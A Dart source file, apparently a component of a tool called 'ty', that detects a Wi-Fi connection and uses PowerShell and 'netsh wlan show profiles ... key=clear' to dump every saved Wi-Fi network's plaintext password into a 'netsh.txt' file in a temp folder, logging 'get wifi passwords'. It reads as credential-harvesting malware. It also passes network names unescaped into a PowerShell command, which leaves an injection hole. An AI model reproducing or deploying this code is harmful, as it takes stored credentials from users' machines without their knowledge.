import 'dart:convert';
import 'dart:io';

import 'package:ty/src/enviroment/enviroments.dart';
import 'package:ty/src/logger/log_manager.dart';

enum TypeConnection { wifi, other }

class WifiManager {
  static Future<void> getWifiInformation({bool allCredential = true}) async {
    final TypeConnection typeConnection = await _typeConnection();

    if (typeConnection == TypeConnection.wifi) {
      try {
        // Executa o netsh para obter a lista bruta de perfis de Wi-Fi.
        final ProcessResult result = await _processRunForWifi();

        final String output = result.stdout.toString();

        final List<String> networks = [];

        final List<String> getListNamesWifi = output
            .split('\n')
            .where((lines) => lines.contains(':'))
            .map((lines) => lines.split(':').last.trim())
            .toList();

        // Remove nomes vazios, mantendo só as redes válidas sem caracteres especiais.
        for (final String network in getListNamesWifi) {
          if (network.isNotEmpty) networks.add(network);
        }

        // Para cada rede encontrada, busca os detalhes completos (com a senha).
        for (final String net in networks) {
          final ProcessResult result = await _processRunForWifi(net);

          // A saída vem como bytes; decodifica explicitamente em UTF-8.
          final String decodeUTF8 = utf8.decode(result.stdout as List<int>);

          for (final String info in decodeUTF8.split('\n')) {
            final Map<String, String> data = _parse(decodeUTF8);

            if (!allCredential) {
              // Verifica se a rede possui chave de segurança definida.
              String? statusKeySecurity = data['Chave de segurança']
                  ?.toLowerCase();

              bool presentkey = statusKeySecurity == 'presente';

              // Só grava a rede se a chave de segurança estiver presente.
              if (statusKeySecurity != null && presentkey) {
                await _createFileCredentialsNetwork(info);
              }
            } else {
              // Grava a informação de qualquer forma.
              await _createFileCredentialsNetwork(info);
            }
          }
        }
        await LogManager.onLog(
          '[ ty ] <Wifi> get wifi passwords',
          statusError: 'GET',
        );
      } catch (err) {
        await LogManager.onLog(err.toString());
      }
    }
  }

  static Future<void> _createFileCredentialsNetwork(String info) async {
    final String tempPath = Enviroments.createTemp;

    File file = File('$tempPath/netsh.txt');
    await file.writeAsString(info, mode: .append);
  }

  static Map<String, String> _parse(String decode) {
    final Map<String, String> data = {};

    for (final String linha in decode.split('\n')) {
      final int pos = linha.indexOf(':');

      if (pos == -1) continue;

      final String chave = linha.substring(0, pos).trim();
      final String valor = linha.substring(pos + 1).trim();

      if (chave.isNotEmpty) {
        data[chave] = valor;
      }
    }

    return data;
  }

  static Future<ProcessResult> _processRunForWifi([String? networks]) async {
    final bool isNotNull = networks != null;

    return await Process.run(
      'powershell',
      [
        'netsh',
        'wlan',
        'show',
        'profiles',
        // Nome da rede específica (só quando há um nome informado).
        isNotNull ? "name='$networks'" : '',
        // Pede a exibição da senha em texto claro (só na busca detalhada).
        isNotNull ? 'key=clear' : '',
      ],
      // Na busca detalhada, mantém a saída em bytes (null) para decodificar
      // em UTF-8; na listagem, usa o encoding padrão do sistema.
      stderrEncoding: isNotNull ? null : systemEncoding,
      stdoutEncoding: isNotNull ? null : systemEncoding,
    );
  }

  static Future<TypeConnection> _typeConnection() async {
    // Find-NetRoute pergunta ao Windows qual interface ele usaria para chegar
    // num IP externo (não envia nenhum pacote). Depois lemos o tipo físico dela.
    const String script = r'''
$idx = (Find-NetRoute -RemoteIPAddress 8.8.8.8 -ErrorAction SilentlyContinue |
        Select-Object -First 1).InterfaceIndex
if ($idx) { (Get-NetAdapter -InterfaceIndex $idx).PhysicalMediaType }
''';

    final ProcessResult run = await Process.run('powershell', [
      '-NoProfile',
      '-NonInteractive',
      '-Command',
      script,
    ]);

    final String type = (run.stdout as String).trim();

    // "Native 802.11"
    if (type.contains('802.11')) {
      return TypeConnection.wifi;
    }
    return TypeConnection.other; // VPN, "Unspecified", "Wireless WAN" (4G) etc.
  }
}
